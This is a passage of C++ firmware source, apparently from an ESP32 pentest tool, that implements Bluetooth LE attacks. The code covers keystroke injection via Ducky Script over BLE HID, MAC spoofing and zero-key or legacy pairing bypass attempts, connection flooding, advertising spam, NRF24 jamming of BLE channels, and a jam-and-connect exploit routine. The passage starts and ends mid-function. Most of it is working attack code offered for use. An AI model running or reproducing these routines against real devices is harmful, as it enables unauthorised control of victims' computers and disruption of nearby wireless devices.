    else if (key == "UP") keycode = 0x52;
    else if (key == "DOWN") keycode = 0x51;
    else if (key == "LEFT") keycode = 0x50;
    else if (key == "RIGHT") keycode = 0x4F;
    else if (key == "DELETE") keycode = 0x4C;
    else if (key == "HOME") keycode = 0x4A;
    else if (key == "END") keycode = 0x4D;
    else if (key == "INSERT") keycode = 0x49;
    else if (key == "PAGEUP") keycode = 0x4B;
    else if (key == "PAGEDOWN") keycode = 0x4E;
    else if (key == "F1") keycode = 0x3A;
    else if (key == "F2") keycode = 0x3B;
    else if (key == "F3") keycode = 0x3C;
    else if (key == "F4") keycode = 0x3D;
    else if (key == "F5") keycode = 0x3E;
    else if (key == "F6") keycode = 0x3F;
    else if (key == "F7") keycode = 0x40;
    else if (key == "F8") keycode = 0x41;
    else if (key == "F9") keycode = 0x42;
    else if (key == "F10") keycode = 0x43;
    else if (key == "F11") keycode = 0x44;
    else if (key == "F12") keycode = 0x45;

    return sendHIDReport(pChar, modifier, keycode);
}

bool HIDDuckyService::sendComboKey(NimBLERemoteCharacteristic *pChar, const String &combo) {
    uint8_t modifier = 0;
    String keyPart;

    if (combo.startsWith("CTRL-")) {
        modifier |= 0x01;
        keyPart = combo.substring(5);
    } else if (combo.startsWith("ALT-")) {
        modifier |= 0x04;
        keyPart = combo.substring(4);
    } else if (combo.startsWith("SHIFT-")) {
        modifier |= 0x02;
        keyPart = combo.substring(6);
    } else if (combo.startsWith("GUI-")) {
        modifier |= 0x08;
        keyPart = combo.substring(4);
    } else return false;

    if (keyPart.length() == 1) {
        char keyChar = keyPart.charAt(0);
        DuckyScriptEngine::HIDKeycode kc = duckyEngine.charToKeycode(keyChar);
        return sendHIDReport(pChar, modifier, kc.keycode);
    }

    if (keyPart == "a" || keyPart == "A") return sendHIDReport(pChar, modifier, 0x04);
    else if (keyPart == "c" || keyPart == "C") return sendHIDReport(pChar, modifier, 0x06);
    else if (keyPart == "v" || keyPart == "V") return sendHIDReport(pChar, modifier, 0x19);
    else if (keyPart == "x" || keyPart == "X") return sendHIDReport(pChar, modifier, 0x1B);
    else if (keyPart == "z" || keyPart == "Z") return sendHIDReport(pChar, modifier, 0x1D);
    else if (keyPart == "ENTER") return sendHIDReport(pChar, modifier, 0x28);
    else if (keyPart == "ESC") return sendHIDReport(pChar, modifier, 0x29);
    else if (keyPart == "TAB") return sendHIDReport(pChar, modifier, 0x2B);
    else if (keyPart == "SPACE") return sendHIDReport(pChar, modifier, 0x2C);
    else if (keyPart == "DELETE") return sendHIDReport(pChar, modifier, 0x4C);

    return false;
}

bool HIDDuckyService::sendGUIKey(NimBLERemoteCharacteristic *pChar, char key) {
    uint8_t modifier = 0x08;
    DuckyScriptEngine::HIDKeycode kc = duckyEngine.charToKeycode(key);
    return sendHIDReport(pChar, modifier, kc.keycode);
}

bool HIDDuckyService::injectDuckyScript(NimBLEAddress target, const String &script) {
    if (!duckyEngine.loadFromString(script)) return false;

    bool hasHFP = false;
    String deviceName = "";
    DeviceInfo info;

    for (size_t i = 0; i < scannerData.size(); i++) {
        if (scannerData.getDeviceInfo(i, info)) {
            if (info.address == target.toString().c_str()) {
                deviceName = info.name;
                hasHFP = info.hasHFP;
                break;
            }
        }
    }

    if (hasHFP && !deviceName.isEmpty()) {
        showAttackProgress("Device has HFP, checking exposure...", TFT_CYAN);
        HFPExploitEngine hfp;
        if (hfp.testCVE202536911(target)) {
            showAttackProgress("HFP exposed. Establishing connection...", TFT_GREEN);
            if (hfp.establishHFPConnection(target)) {
                showAttackProgress("HFP connected, executing script...", TFT_BLUE);
                return executeDuckyScript(target);
            }
        }
        showAttackProgress("HFP failed, trying regular connection...", TFT_ORANGE);
    }

    return executeDuckyScript(target);
}

bool HIDDuckyService::injectDuckyScriptFromSD(NimBLEAddress target, const String &filename) {
    if (!duckyEngine.loadFromSD(filename)) return false;
    return executeDuckyScript(target);
}

bool HIDDuckyService::executeDuckyScript(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!duckyEngine.isLoaded()) return false;

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Finding HID service...", TFT_GREEN);

    NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
    if (!pHIDService) {
        showAttackResult(false, "No HID service found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pReportChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
    for (auto &ch : chars) {
        std::string uuidStr = ch->getUUID().toString();
        if ((uuidStr.find("2a4d") != std::string::npos || uuidStr.find("2a22") != std::string::npos ||
             uuidStr.find("2a32") != std::string::npos) &&
            ch->canWrite()) {
            pReportChar = ch;
            break;
        }
    }

    if (!pReportChar) {
        showAttackResult(false, "No writable HID characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    showAttackProgress("Executing Ducky Script...", TFT_BLUE);
    std::vector<DuckyCommand> commands = duckyEngine.getCommands();
    bool success = true;
    // A script with no key commands (comments/DELAY only) sent nothing to the
    // device; reporting "executed" for that was a false success.
    bool sentAny = false;
    int currentDelay = defaultDelay;

    for (size_t i = 0; i < commands.size(); i++) {
        DuckyCommand cmd = commands[i];
        if (i % 5 == 0)
            showAttackProgress(
                String("Executing command " + String(i + 1) + "/" + String(commands.size())).c_str(), TFT_BLUE
            );

        if (cmd.command == "DELAY") delay(cmd.delay_ms);
        else if (cmd.command == "DEFAULT_DELAY") currentDelay = cmd.delay_ms;
        else if (cmd.command == "STRING") {
            if (!sendString(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        } else if (cmd.command == "GUI") {
            if (cmd.parameter.length() > 0) {
                if (!sendGUIKey(pReportChar, cmd.parameter.charAt(0))) {
                    success = false;
                    break;
                }
                sentAny = true;
            }
            delay(currentDelay);
        } else if (cmd.command == "COMBO") {
            if (!sendComboKey(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        } else if (cmd.command == "SPECIAL") {
            if (!sendSpecialKey(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);

    if (success && !sentAny) {
        showAttackResult(false, "No key commands in script");
        return false;
    }
    if (success) showAttackResult(true, "Script sent, writes accepted");
    else showAttackResult(false, "Script send failed partway");
    return success;
}

bool HIDDuckyService::forceInjectDuckyScript(
    NimBLEAddress target, const String &script, const String &deviceName, int rssi
) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!duckyEngine.loadFromString(script)) {
        showAttackResult(false, "Failed to parse script");
        return false;
    }

    HIDExploitEngine hidExploit;
    HIDConnectionResult connResult;

    if (deviceName.isEmpty() || rssi == 0) {
        connResult = hidExploit.forceHIDConnection(target, "Unknown HID Device", -60);
    } else {
        connResult = hidExploit.forceHIDConnection(target, deviceName, rssi);
    }

    if (!connResult.success) {
        showAttackResult(false, "Failed to establish HID connection");
        return false;
    }

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to create client after exploit");
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Finding HID service...", TFT_GREEN);

    NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
    if (!pHIDService) {
        showAttackResult(false, "No HID service found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pReportChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
    for (auto &ch : chars) {
        std::string uuidStr = ch->getUUID().toString();
        if ((uuidStr.find("2a4d") != std::string::npos || uuidStr.find("2a22") != std::string::npos ||
             uuidStr.find("2a32") != std::string::npos) &&
            ch->canWrite()) {
            pReportChar = ch;
            break;
        }
    }

    if (!pReportChar) {
        showAttackResult(false, "No writable HID characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    showAttackProgress("Executing Ducky Script...", TFT_BLUE);
    std::vector<DuckyCommand> commands = duckyEngine.getCommands();
    bool success = true;
    bool sentAny = false;
    int currentDelay = defaultDelay;

    for (size_t i = 0; i < commands.size(); i++) {
        DuckyCommand cmd = commands[i];

        if (cmd.command == "DELAY") delay(cmd.delay_ms);
        else if (cmd.command == "DEFAULT_DELAY") currentDelay = cmd.delay_ms;
        else if (cmd.command == "STRING") {
            if (!sendString(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        } else if (cmd.command == "GUI") {
            if (cmd.parameter.length() > 0) {
                if (!sendGUIKey(pReportChar, cmd.parameter.charAt(0))) {
                    success = false;
                    break;
                }
                sentAny = true;
            }
            delay(currentDelay);
        } else if (cmd.command == "COMBO") {
            if (!sendComboKey(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        } else if (cmd.command == "SPECIAL") {
            if (!sendSpecialKey(pReportChar, cmd.parameter)) {
                success = false;
                break;
            }
            sentAny = true;
            delay(currentDelay);
        }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);

    if (success && !sentAny) {
        showAttackResult(false, "No key commands in script");
        return false;
    }
    if (success) showAttackResult(true, "Script sent, writes accepted");
    else showAttackResult(false, "Script send failed partway");
    return success;
}

void HIDDuckyService::setDefaultDelay(int delay_ms) { defaultDelay = delay_ms; }
size_t HIDDuckyService::getScriptSize() { return duckyEngine.getCommandCount(); }

//=============================================================================
// Auth Bypass Engine
//=============================================================================

AuthBypassEngine::AuthBypassEngine() {
    uint8_t defaultKey[16] = {0};
    addKnownDevice("Windows-PC", "AA:BB:CC:DD:EE:FF", defaultKey);
    addKnownDevice("Android-Phone", "11:22:33:44:55:66", defaultKey);
    addKnownDevice("MacBook-Pro", "FF:EE:DD:CC:BB:AA", defaultKey);
}

void AuthBypassEngine::addKnownDevice(const String &name, const String &address, uint8_t linkKey[16]) {
    PairedDevice device;
    device.name = name;
    device.address = address;
    memcpy(device.linkKey, linkKey, 16);
    device.bondedAt = millis();
    knownDevices.push_back(device);
}

String AuthBypassEngine::getSpoofAddress(const String &targetName) {
    for (auto &device : knownDevices) {
        if (targetName.indexOf("Windows") != -1 && device.name.indexOf("Windows") != -1)
            return device.address;
        if (targetName.indexOf("Android") != -1 && device.name.indexOf("Android") != -1)
            return device.address;
        if (targetName.indexOf("Mac") != -1 && device.name.indexOf("Mac") != -1) return device.address;
    }
    return "AA:BB:CC:DD:EE:FF";
}

bool AuthBypassEngine::attemptSpoofConnection(NimBLEAddress target, const String &targetName) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    String spoofAddress = getSpoofAddress(targetName);
    showAttackProgress(String("Spoofing as: " + spoofAddress).c_str(), TFT_CYAN);

    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(500)) return false;
    if (!BLEStateManager::initBLE(spoofAddress, ESP_PWR_LVL_P9)) return false;
    NimBLEDevice::setSecurityAuth(true, true, true);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(8 * 1000);
    pClient->setConnectionParams(12, 12, 0, 400);
    bool connected = pClient->connect(target, true);

    if (connected) {
        // A plain GATT connection is not an auth bypass. The bypass only exists
        // if pairing (auth) also succeeds while impersonating another device.
        bool authOk = pClient->secureConnection();
        showAttackProgress(
            authOk ? "Spoof + pairing accepted!" : "Connected, but auth was refused",
            authOk ? TFT_GREEN : TFT_ORANGE
        );
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return authOk;
    }
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool AuthBypassEngine::forceRepairing(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Attempting forced re-pairing...", TFT_YELLOW);
    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(500)) return false;
    if (!BLEStateManager::initBLE("Forced-Pair", ESP_PWR_LVL_P9)) return false;
    NimBLEDevice::setSecurityAuth(false, false, false);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(10 * 1000);
    bool connected = pClient->connect(target, false);

    if (connected) {
        bool bonded = pClient->secureConnection();
        showAttackProgress(
            bonded ? "Re-pairing accepted!" : "Connected, but pairing was refused",
            bonded ? TFT_GREEN : TFT_ORANGE
        );
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return bonded;
    }
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool AuthBypassEngine::exploitAuthBypass(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Testing authentication bypass...", TFT_ORANGE);
    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(500)) return false;
    if (!BLEStateManager::initBLE("Zero-Key-Auth", ESP_PWR_LVL_P9)) return false;
    NimBLEDevice::setSecurityAuth(true, false, false);

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(8 * 1000);
    bool connected = pClient->connect(target, true);

    if (connected) {
        // Auth bypass requires pairing to complete without a key. Plain
        // connect() succeeds on most devices and proves nothing.
        bool authOk = pClient->secureConnection();
        showAttackProgress(
            authOk ? "Zero-key pairing accepted!" : "Connected, but auth was required",
            authOk ? TFT_GREEN : TFT_ORANGE
        );
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return authOk;
    }
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);

    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(500)) return false;
    if (!BLEStateManager::initBLE("Legacy-Pair", ESP_PWR_LVL_P9)) return false;
    NimBLEDevice::setSecurityAuth(false, true, false);

    pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(10 * 1000);
    connected = pClient->connect(target, true);

    if (connected) {
        bool authOk = pClient->secureConnection();
        showAttackProgress(
            authOk ? "Legacy pairing accepted!" : "Connected, but legacy auth was refused",
            authOk ? TFT_GREEN : TFT_ORANGE
        );
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        cleanup.disable();
        return authOk;
    }
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

//=============================================================================
// Multi Connection Attack
//=============================================================================

MultiConnectionAttack::MultiConnectionAttack() {}
MultiConnectionAttack::~MultiConnectionAttack() { cleanup(); }

bool MultiConnectionAttack::connectionFloodSingle(NimBLEAddress target, int timeout) {
    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(100)) return false;
    if (!BLEStateManager::initBLE("Bruce-Flooder", ESP_PWR_LVL_P9)) return false;

    NimBLEClient *pClient = NimBLEDevice::createClient();
    if (!pClient) return false;

    BLEStateManager::registerClient(pClient);

    pClient->setConnectTimeout(timeout * 1000);
    bool connected = pClient->connect(target, false);

    if (connected) {
        activeConnections.push_back(pClient);
        return true;
    }
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    return false;
}

bool MultiConnectionAttack::connectionFlood(std::vector<NimBLEAddress> targets, int attemptsPerTarget) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("WARNING: Connection flood may disrupt BLE. Continue?")) return false;
    showAttackProgress("Starting connection flood...", TFT_ORANGE);

    bool anySuccess = false;
    for (int attempt = 0; attempt < attemptsPerTarget; attempt++) {
        showAttackProgress(
            String("Flood attempt " + String(attempt + 1) + "/" + String(attemptsPerTarget)).c_str(),
            TFT_YELLOW
        );
        for (auto &target : targets) {
            if (check(EscPress)) break;
            if (connectionFloodSingle(target, 2)) anySuccess = true;
            if (bleSuiteDelayEsc(50)) break;
        }
        if (check(EscPress)) break;
    }

    this->cleanup();
    cleanup.disable();
    if (anySuccess) showAttackResult(true, "Connection flood completed");
    else showAttackResult(false, "Flood attack failed");
    return anySuccess;
}

bool MultiConnectionAttack::advertisingSpamSingle(NimBLEAddress target) {
    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(300)) return false;
    if (!BLEStateManager::initBLE("Bruce-Spammer", ESP_PWR_LVL_P9)) return false;

    NimBLEAdvertising *pAdvertising = NimBLEDevice::getAdvertising();
    if (!pAdvertising) return false;

    // Build the payload as one explicit AD sequence. The three separate helpers
    // (manufacturer data + name + 128-bit UUID) together need 42 bytes, and
    // NimBLE silently rejects whatever does not fit in the 31-byte legacy PDU —
    // every return value was ignored, so the UUID and part of the name never
    // reached the air while the UI counted a batch anyway.
    BLEAdvertisementData adv;
    adv.setFlags(0x06);
    uint8_t bruceData[] = {0xFF, 0xFF, 'B', 'R', 'U', 'C', 'E'};
    adv.setManufacturerData(bruceData, sizeof(bruceData));
    adv.setName("Bruce-Spammer");
    pAdvertising->setAdvertisementData(adv);
    // Non-connectable: a connectable spam keeps the Flags AD element mandatory
    // and stops advertising the moment a peer connects, which silently ends the
    // attack while the UI still reports success. Discoverable must be NON too,
    // or NimBLE picks ADV_SCAN_IND (still scannable, still wants Flags).
    pAdvertising->setConnectableMode(BLE_GAP_CONN_MODE_NON);
    pAdvertising->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);

    if (!pAdvertising->start(0)) {
        // Advertising refused: a bare "success" here would report a spam that
        // never reached the air.
        return false;
    }
    bleSuiteDelayEsc(100);
    pAdvertising->stop();
    return true;
}

bool MultiConnectionAttack::advertisingSpam(std::vector<NimBLEAddress> targets) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("WARNING: This will spam BLE ads. Continue?")) return false;
    showAttackProgress("Starting advertising spam...", TFT_ORANGE);

    const int SPAM_DURATION = 10000;
    unsigned long startTime = millis();
    int spamCount = 0;

    while (millis() - startTime < SPAM_DURATION) {
        if (check(EscPress)) break;
        for (auto &target : targets) {
            if (check(EscPress)) break;
            // Count only batches the host actually accepted; the old counter
            // incremented once per loop iteration regardless of start().
            if (advertisingSpamSingle(target)) spamCount++;
        }
        if (spamCount % 10 == 0)
            showAttackProgress(
                String("Spammed " + String(spamCount) + " advertisements").c_str(), TFT_YELLOW
            );
        if (bleSuiteDelayEsc(150)) break;
    }

    BLEStateManager::deinitBLE(true);
    cleanup.disable();
    bool sent = spamCount > 0;
    if (sent) showAttackResult(true, String("Sent " + String(spamCount) + " spam batches").c_str());
    else showAttackResult(false, "No advertisement cycle completed");
    return sent;
}

bool MultiConnectionAttack::nrf24JamAttack(int jamMode) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Jam BLE frequencies? This may disrupt nearby devices.")) return false;
    showAttackProgress("Initializing NRF24 for BLE jamming...", TFT_WHITE);

    if (!isNRF24Available()) {
        showAttackResult(false, "NRF24 module not available");
        return false;
    }

    BLEJamMode bleMode;
    switch (jamMode) {
        case 0: bleMode = BLE_JAM_ADV_CHANNELS; break;
        case 1: bleMode = BLE_JAM_HOP_ADV; break;
        case 2: bleMode = BLE_JAM_HOP_ALL; break;
        default: bleMode = BLE_JAM_ADV_CHANNELS;
    }

    showAttackProgress("Starting BLE jamming attack...", TFT_ORANGE);
    bool success = startBLEJammer(bleMode);

    if (success) {
        // The jammer used to sit in a blocking info screen, which meant
        // updateBLEJammer() never ran and the channel-hopping modes stayed on
        // one frequency. Pump it here and show the real channel.
        uint32_t lastPaint = 0;
        unsigned long started = millis();
        while (!check(EscPress) && !check(SelPress) && !check(AnyKeyPress)) {
            updateBLEJammer();
            if (millis() - lastPaint > 300) {
                lastPaint = millis();
                int ch = getCurrentBLEChannel();
                tft.fillScreen(bruceConfig.bgColor);
                drawMainBorderWithTitle("BLE Jammer");
                tft.setTextSize(FP);
                tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
                tft.drawString(
                    String("Mode: ") + (bleMode == BLE_JAM_ADV_CHANNELS  ? "Adv channels"
                                        : bleMode == BLE_JAM_HOP_ADV    ? "Hop adv"
                                        : bleMode == BLE_JAM_HOP_ALL    ? "Hop all"
                                                                        : "Fixed"),
                    12, 45, 1
                );
                tft.drawString("Channel: " + (ch >= 0 ? String(ch) : String("-")), 12, 62, 1);
                tft.drawString("Time: " + String((millis() - started) / 1000) + "s", 12, 79, 1);
                tft.setTextColor(getColorVariation(bruceConfig.priColor, 8, -1), bruceConfig.bgColor);
                tft.drawString("Any key stops", 12, 100, 1);
            }
            vTaskDelay(pdMS_TO_TICKS(20));
        }
        stopBLEJammer();
        cleanup.disable();
        showAttackResult(true, "BLE jamming stopped");
        return true;
    }

    showAttackResult(false, "Failed to start BLE jamming");
    return false;
}

bool MultiConnectionAttack::jamAndConnect(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Jam BLE while attempting exploit connection?")) return false;
    showAttackProgress("Jam & Connect attack starting...", TFT_ORANGE);

    bool jamStarted = jamBLEAdvertisingChannels();
    if (!jamStarted) {
        showAttackResult(false, "Failed to start jamming");
        return false;
    }

    delay(300);
    showAttackProgress("Jamming active - attempting connection...", TFT_YELLOW);

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    stopBLEJammer();
    delay(200);

    if (pClient) {
        showAttackProgress("Connected! Testing for exploit...", TFT_GREEN);

        // executeSilent() calls prepareForConnection(), which deinitBLE()s the
        // whole stack — destroying pClient and every pointer into it. The old
        // code then called pClient->disconnect()/deleteClient() on that freed
        // object (use-after-free). Close our probe connection first; the
        // exploit opens its own.
        pClient->disconnect();
        delay(100);
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        pClient = nullptr;
        cleanup.disable();

        WhisperPairExploit exploit;
        bool exploitSuccess = exploit.executeSilent(target);

        if (exploitSuccess) showAttackResult(true, "Jam & Connect exploit successful!");
        else showAttackResult(false, "Connected, payload rejected");
        return exploitSuccess;
    }
    showAttackResult(false, "Jam & Connect attack failed");
    return false;
}

void MultiConnectionAttack::cleanup() {
    for (auto &client : activeConnections) {
        if (client) {
            client->disconnect();
            BLEStateManager::unregisterClient(client);
            NimBLEDevice::deleteClient(client);
        }
    }
    activeConnections.clear();
    BLEStateManager::deinitBLE(true);
}

//=============================================================================
// Vulnerability Scanner
//=============================================================================

VulnerabilityScanner::VulnerabilityScanner() { vulnerabilityChecks.clear(); }

void VulnerabilityScanner::scanDevice(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Scanning for vulnerabilities...", TFT_BLUE);
    WhisperPairExploit exploit;
    bool fastPairVuln = exploit.executeSilent(target);

    std::vector<String> lines;
    lines.push_back("VULNERABILITY SCAN REPORT");
    lines.push_back("Target: " + String(target.toString().c_str()));
    lines.push_back("WhisperPair payload: " + String(fastPairVuln ? "ACCEPTED" : "REJECTED"));

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (pClient) {
        BLEStateManager::registerClient(pClient);

        bool hasHID = false, hasAVRCP = false, writeAccess = false;
        const std::vector<NimBLERemoteService *> &services = pClient->getServices(true);
        for (auto &service : services) {
            std::string uuidStr = service->getUUID().toString();
            if (uuidStr.find("1812") != std::string::npos) hasHID = true;
            if (uuidStr.find("110e") != std::string::npos || uuidStr.find("110f") != std::string::npos)
                hasAVRCP = true;

            const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
            for (auto &ch : chars) {
                if (ch->canWrite()) {
                    writeAccess = true;
                    break;
                }
            }
        }

        lines.push_back("HID Service Present: " + String(hasHID ? "YES" : "NO"));
        lines.push_back("AVRCP Service Present: " + String(hasAVRCP ? "YES" : "NO"));
        lines.push_back("Write Access Available: " + String(writeAccess ? "YES" : "NO"));
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
    }

    cleanup.disable();
    showDeviceInfoScreen("SCAN RESULTS", lines, TFT_BLUE, TFT_WHITE);
}

void VulnerabilityScanner::addCustomCheck(
    const String &name, bool (*checkFunc)(NimBLEAddress), const String &desc
) {
    VulnCheck check;
    check.name = name;
    check.checkFunction = checkFunc;
    check.description = desc;
    vulnerabilityChecks.push_back(check);
}

void VulnerabilityScanner::runAllChecks(NimBLEAddress target) {
    for (auto &check : vulnerabilityChecks)
        if (check.checkFunction) bool result = check.checkFunction(target);
}

std::vector<String> VulnerabilityScanner::getVulnerabilities() {
    std::vector<String> vulns;
    return vulns;
}

//=============================================================================
// HID Attack Service
//=============================================================================

bool HIDAttackServiceClass::injectKeystrokes(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Attempt HID keystroke injection?")) return false;

    bool hasHFP = false;
    String deviceName = "";
    DeviceInfo info;

    for (size_t i = 0; i < scannerData.size(); i++) {
        if (scannerData.getDeviceInfo(i, info)) {
            if (info.address == target.toString().c_str()) {
                deviceName = info.name;
                hasHFP = info.hasHFP;
                break;
            }
        }
    }

    if (hasHFP && !deviceName.isEmpty()) {
        showAttackProgress("Trying HFP exploit first...", TFT_CYAN);
        HFPExploitEngine hfp;
        if (hfp.executeHFPAttackChain(target)) {
            showAttackProgress("HFP reachable! Proceeding to HID...", TFT_GREEN);
        } else {
            showAttackProgress("HFP failed, trying direct HID...", TFT_ORANGE);
        }
    }

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Finding HID service...", TFT_GREEN);

    NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
    if (!pHIDService) {
        showAttackResult(false, "No HID service found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pReportChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
    for (auto &ch : chars) {
        std::string uuidStr = ch->getUUID().toString();
        if ((uuidStr.find("2a4d") != std::string::npos || uuidStr.find("2a22") != std::string::npos ||
             uuidStr.find("2a32") != std::string::npos) &&
            ch->canWrite()) {
            pReportChar = ch;
            break;
        }
    }

    if (!pReportChar) {
        showAttackResult(false, "No writable HID characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    bool anySent = false;
    uint8_t enterKey[] = {0x00, 0x00, 0x28, 0x00, 0x00, 0x00, 0x00, 0x00};
    uint8_t windowsKey[] = {0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
    uint8_t nullReport[] = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};

    bool sent1 = pReportChar->writeValue(enterKey, sizeof(enterKey), true);
    if (sent1) anySent = true;
    delay(300);
    bool sent2 = pReportChar->writeValue(windowsKey, sizeof(windowsKey), true);
    if (sent2) anySent = true;
    delay(300);
    bool sent3 = pReportChar->writeValue(nullReport, sizeof(nullReport), true);
    if (sent3) anySent = true;

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);
    return anySent;
}

bool HIDAttackServiceClass::forceHIDKeystrokes(NimBLEAddress target, const String &deviceName, int rssi) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    HIDExploitEngine hidExploit;
    HIDConnectionResult connResult = hidExploit.forceHIDConnection(target, deviceName, rssi);
    if (!connResult.success) {
        showAttackResult(false, "Failed to establish HID connection");
        return false;
    }

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to create client after exploit");
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Finding HID service...", TFT_GREEN);

    NimBLERemoteService *pHIDService = pClient->getService(NimBLEUUID((uint16_t)0x1812));
    if (!pHIDService) {
        showAttackResult(false, "No HID service found");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    NimBLERemoteCharacteristic *pReportChar = nullptr;
    const std::vector<NimBLERemoteCharacteristic *> &chars = pHIDService->getCharacteristics(true);
    for (auto &ch : chars) {
